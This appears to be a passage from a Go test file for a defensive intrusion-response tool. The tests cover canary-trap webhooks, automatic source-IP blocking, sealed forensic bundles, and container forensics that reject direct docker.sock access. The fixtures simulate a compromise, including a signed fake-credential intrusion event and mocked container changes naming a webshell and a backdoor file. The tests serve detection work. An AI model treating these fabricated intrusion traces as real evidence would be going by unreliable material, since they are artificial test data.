		t.Fatalf("RunDefend(SSH target) failed: %v", err)
	}
	if sshRes.Report.FinalMode != agents.ModeEmergencyIR || sshRes.Report.ForensicBundle == nil {
		t.Fatalf("expected SSH compromise auto-escalation + sealed bundle, got mode=%s bundle=%v",
			sshRes.Report.FinalMode, sshRes.Report.ForensicBundle)
	}
	if got := sshHost.requests(); len(got) != 0 {
		t.Fatalf("a break-in on another server changed the machine KYUU runs on: %v", got)
	}
	blocks := 0
	for _, a := range sshRes.Report.Containment.Actions {
		if a.Kind != string(containment.ActionBlockSourceIP) {
			continue // the account is root, which is refused before that
		}
		blocks++
		if a.Status != string(containment.StatusDrafted) || !strings.Contains(a.Reason, "KYUU does not run on") {
			t.Errorf("%s %s: status %s, reason %q", a.Kind, a.Target, a.Status, a.Reason)
		}
	}
	if blocks == 0 {
		t.Errorf("the report does not name the block: %+v", sshRes.Report.Containment)
	}

	// Part 2: Verify `kyuu serve` Canary INTRUSION Auto-Freeze & Auto-Contain Hook end-to-end!
	compDir, _ := buildV4CompromisedHostFixture(t)
	runOn(t, compDir)
	serveDir := t.TempDir()
	cfgPath := filepath.Join(serveDir, "kyuu.yaml")
	forensicsDir := filepath.Join(serveDir, "serve-forensics")

	cfg := core.DefaultConfig()
	cfg.Storage.DBPath = filepath.Join(serveDir, "kyuu.db")
	cfg.Storage.VaultPath = filepath.Join(serveDir, "vault.enc")
	cfg.Storage.LedgerPath = filepath.Join(serveDir, "audit_ledger.jsonl")
	cfg.Serve.ListenAddr = "127.0.0.1:0"
	cfg.Serve.AuditInterval = "168h"
	cfg.Targets = []core.TargetConfig{{
		ID:          "host-edge-01",
		Name:        "host-edge-01",
		Type:        core.TargetTypeFixture,
		FixturePath: compDir,
	}}

	serveGlobal := GlobalOptions{
		ConfigPath: cfgPath,
		NoLLM:      true,
		NoColor:    true,
		Passphrase: "v4-serve-intrusion-pass",
		Stdout:     &bytes.Buffer{},
		Stderr:     &bytes.Buffer{},
	}

	vault, err := OpenVaultIfNeeded(serveGlobal, &cfg, true)
	if err != nil {
		t.Fatalf("OpenVaultIfNeeded: %v", err)
	}
	hmacSecret := "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
	if err := vault.Set("canary_hmac", hmacSecret); err != nil {
		t.Fatalf("vault.Set: %v", err)
	}
	cfg.Serve.CanaryHMACVaultRef = "canary_hmac"
	if err := core.SaveConfig(cfgPath, &cfg); err != nil {
		t.Fatalf("SaveConfig: %v", err)
	}

	// Issue a real internal fake_env canary trap into SQLite so traps.Receiver validates it!
	st, err := store.Open(cfg.Storage.DBPath)
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	ledger, err := security.OpenLedger(cfg.Storage.LedgerPath)
	if err != nil {
		t.Fatalf("OpenLedger: %v", err)
	}
	trapReg := core.NewRegistry()
	_ = traps.RegisterAll(trapReg)
	planner, err := traps.NewPlanner(trapReg, st, ledger)
	if err != nil {
		t.Fatalf("NewPlanner: %v", err)
	}
	trapBundle, err := planner.Plan(context.Background(), traps.PlanOptions{
		Actor: "test-operator",
		Specs: []core.TrapSpec{{
			PluginID:      traps.PluginIDFakeEnv,
			Tier:          core.TrapTierInternal,
			TargetID:      "host-edge-01",
			Host:          "host-edge-01",
			Location:      "/opt/app/.env",
			CallbackURL:   "http://127.0.0.1:8787",
			HMACSecretRef: "canary_hmac",
		}},
		Now: time.Now().UTC(),
	})
	if err != nil {
		t.Fatalf("planner.Plan: %v", err)
	}
	_ = st.Close()
	issuedTrap := trapBundle.Traps[0]

	serveHost := &recordingHostChannel{available: map[string]bool{"host-edge-01": true}}
	readyCh := make(chan string, 1)
	autoRespCh := make(chan IntrusionResponseSummary, 1)

	serveCtx, cancelServe := context.WithCancel(context.Background())
	defer cancelServe()
	serveErrCh := make(chan error, 1)
	go func() {
		serveErrCh <- RunServe(serveCtx, serveGlobal, ServeOptions{
			ListenAddr:         "127.0.0.1:0",
			AutoContain:        "auto",
			ForensicsDir:       forensicsDir,
			EnforcementChannel: serveHost,
			ReadyCh:            readyCh,
			OnAutoResponse: func(s IntrusionResponseSummary) {
				select {
				case autoRespCh <- s:
				default:
				}
			},
		})
	}()

	var boundAddr string
	select {
	case boundAddr = <-readyCh:
	case sErr := <-serveErrCh:
		t.Fatalf("RunServe exited early: %v", sErr)
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for RunServe ReadyCh")
	}

	now := time.Now().UTC()
	fakeCred := "svc_live_" + issuedTrap.TokenID
	payload, _ := json.Marshal(map[string]any{
		"schema_version": "1.0",
		"event_id":       "serve_intrusion_auto_01",
		"timestamp":      now.Format(time.RFC3339),
		"tier":           "internal",
		"decoy_kind":     "fake_env",
		"decoy_id":       issuedTrap.TokenID,
		"self_test":      false,
		"source": map[string]any{
			"ip":      "198.51.100.44",
			"asn":     64512,
			"country": "NL",
		},
		"user_agent": "curl/8.5.0",
		"credential_used": map[string]any{
			"prefix": fakeCred[:min(16, len(fakeCred))],
			"sha256": secrets.HashSecretValue(fakeCred),
			"source": "authorization_bearer",
		},
		"request_summary": map[string]any{
			"method": "POST",
			"path":   "/canary/internal/" + issuedTrap.TokenID,
			"host":   "host-edge-01",
		},
	})
	tsSec := strconv.FormatInt(now.Unix(), 10)
	req, err := http.NewRequestWithContext(context.Background(), http.MethodPost, "http://"+boundAddr+"/_kyuu/webhook", bytes.NewReader(payload))
	if err != nil {
		t.Fatalf("NewRequest: %v", err)
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Kyuu-Timestamp", tsSec)
	req.Header.Set("X-Kyuu-Signature", traps.SignWorkerPayload([]byte(hmacSecret), tsSec, payload))

	httpResp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("POST /_kyuu/webhook failed: %v", err)
	}
	_ = httpResp.Body.Close()
	if httpResp.StatusCode < 200 || httpResp.StatusCode >= 300 {
		t.Fatalf("expected 2xx from canary receiver, got %d", httpResp.StatusCode)
	}

	var autoSummary IntrusionResponseSummary
	select {
	case autoSummary = <-autoRespCh:
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for canary INTRUSION auto-freeze & auto-contain hook")
	}

	cancelServe()
	<-serveErrCh

	if autoSummary.ForensicBundle == nil || autoSummary.ForensicBundle.BundleID == "" {
		t.Fatalf("expected pre-containment ForensicBundle on canary INTRUSION, got %+v", autoSummary)
	}
	if got := serveHost.requests(); len(got) != 1 || !strings.HasSuffix(got[0], " block_source 198.51.100.44") {
		t.Fatalf("the source of the intrusion was not blocked: %v", got)
	}

	// Verify the sealed forensic bundle and ledger hash-chain (reload Vault from disk to pick up generated Ed25519 key)!
	reloadedVault, err := security.OpenVault(cfg.Storage.VaultPath, serveGlobal.Passphrase)
	if err != nil {
		t.Fatalf("OpenVault(reloaded): %v", err)
	}
	serveLedger, err := security.OpenLedger(cfg.Storage.LedgerPath)
	if err != nil {
		t.Fatalf("OpenLedger: %v", err)
	}
	if _, err := forensics.VerifyEvidenceBundleWithLedger(autoSummary.ForensicBundle.BundlePath, nil, reloadedVault, serveLedger); err != nil {
		t.Fatalf("VerifyEvidenceBundleWithLedger(serve auto-freeze bundle) failed: %v", err)
	}
}

func TestV4EphemeralLLMKey_DockerProxyForensics_AndAntiLockoutGuard(t *testing.T) {
	compDir, _ := buildV4CompromisedHostFixture(t)

	// 1. Ephemeral --llm-api-key auto-detection via llm.NewClient against a local httptest OpenAI server.
	var llmHits int
	var mu sync.Mutex
	llmSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		llmHits++
		mu.Unlock()
		if !strings.HasPrefix(r.Header.Get("Authorization"), "Bearer sk-test-ephemeral-v4-key") {
			t.Errorf("unexpected Authorization header %q", r.Header.Get("Authorization"))
		}
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"model":"gpt-4o-mini","choices":[{"message":{"role":"assistant","content":"{\"thought\":\"Finalize step.\",\"done\":true,\"summary\":\"Completed check.\"}"}}],"usage":{"prompt_tokens":20,"completion_tokens":10,"total_tokens":30}}`))
	}))
	defer llmSrv.Close()

	stateDir := t.TempDir()
	res, err := RunDefend(context.Background(), GlobalOptions{
		NoColor:    true,
		Passphrase: "v4-ephemeral-key-pass",
		HTTPClient: llmSrv.Client(),
		Stdout:     &bytes.Buffer{},
		Stderr:     &bytes.Buffer{},
	}, DefendOptions{
		Target:    compDir,
		StateDir:  stateDir,
		LLMAPIKey: "sk-test-ephemeral-v4-key-1234567890",
		LLMURL:    llmSrv.URL,
		Quiet:     true,
	})
	if err != nil {
		t.Fatalf("RunDefend(--llm-api-key) failed: %v", err)
	}
	mu.Lock()
	gotHits := llmHits
	mu.Unlock()
	if !res.Report.LLMUsed || gotHits == 0 {
		t.Fatalf("expected ephemeral --llm-api-key to invoke llm.NewClient, got LLMUsed=%t hits=%d", res.Report.LLMUsed, gotHits)
	}

	// 2. Forensics capture with read-only HTTP docker-socket-proxy container upperdir webshell diff + direct docker.sock rejection.
	if _, err := RunForensicsCapture(context.Background(), GlobalOptions{
		NoColor:    true,
		Passphrase: "v4-docker-sock-reject",
		Stdout:     &bytes.Buffer{},
		Stderr:     &bytes.Buffer{},
	}, ForensicsCaptureOptions{
		Target:         compDir,
		StateDir:       t.TempDir(),
		DockerProxyURL: "unix:///var/run/docker.sock",
		Quiet:          true,
	}); err == nil {
		t.Fatal("expected unix:///var/run/docker.sock to be rejected by ForensicsCapture")
	}

	dockerProxy := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case "/containers/json":
			_, _ = w.Write([]byte(`[{"Id":"c123456789abcdef","Names":["/web-frontend"],"Image":"nginx:1.27"}]`))
		case "/containers/c123456789abcdef/changes":
			_, _ = w.Write([]byte(`[{"Path":"/var/www/html/shell.php","Kind":1},{"Path":"/tmp/.backdoor","Kind":1}]`))
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer dockerProxy.Close()

	capState := t.TempDir()
	capRes, err := RunForensicsCapture(context.Background(), GlobalOptions{
		NoColor:    true,
		Passphrase: "v4-docker-proxy-pass",
		HTTPClient: dockerProxy.Client(),
		Stdout:     &bytes.Buffer{},
		Stderr:     &bytes.Buffer{},
	}, ForensicsCaptureOptions{
		Target:         compDir,
		StateDir:       capState,
		DockerProxyURL: dockerProxy.URL,
		Quiet:          true,
	})
	if err != nil {
		t.Fatalf("RunForensicsCapture(--docker-proxy) failed: %v", err)
	}
	foundContainerTamper := false
	for _, f := range capRes.Findings {
		if f.RuleID == forensics.RuleContainerLayerTamperID {
			foundContainerTamper = true
			break
		}
	}
	if !foundContainerTamper {
		t.Fatalf("expected %s finding from docker-socket-proxy webshell diff, got %+v",
			forensics.RuleContainerLayerTamperID, capRes.Findings)
	}
}

func TestContainmentTargetIsDecidedByTheConnection(t *testing.T) {
	cfg := &core.Config{Targets: []core.TargetConfig{
		{ID: "local", Type: core.TargetTypeSSH, Host: "203.0.113.25"},
		{ID: "this-one", Type: core.TargetTypeLocal, LocalRoot: "/"},
		{ID: "mounted", Type: core.TargetTypeLocal, LocalRoot: "/mnt/backup"},
		{ID: "copy", Type: core.TargetTypeFixture, FixturePath: "/srv/copy"},
	}}
	r := &IntrusionAutoResponder{cfg: cfg}
	for id, here := range map[string]bool{"local": false, "this-one": true, "mounted": false, "copy": false, "web-9.example.com": false} {
		if got := containmentTarget(id, r.resolveAlertTargetSpec(id, id)); got.Here != here || got.ID != id {
			t.Errorf("%s: %+v, want here %t", id, got, here)
		}
	}
}
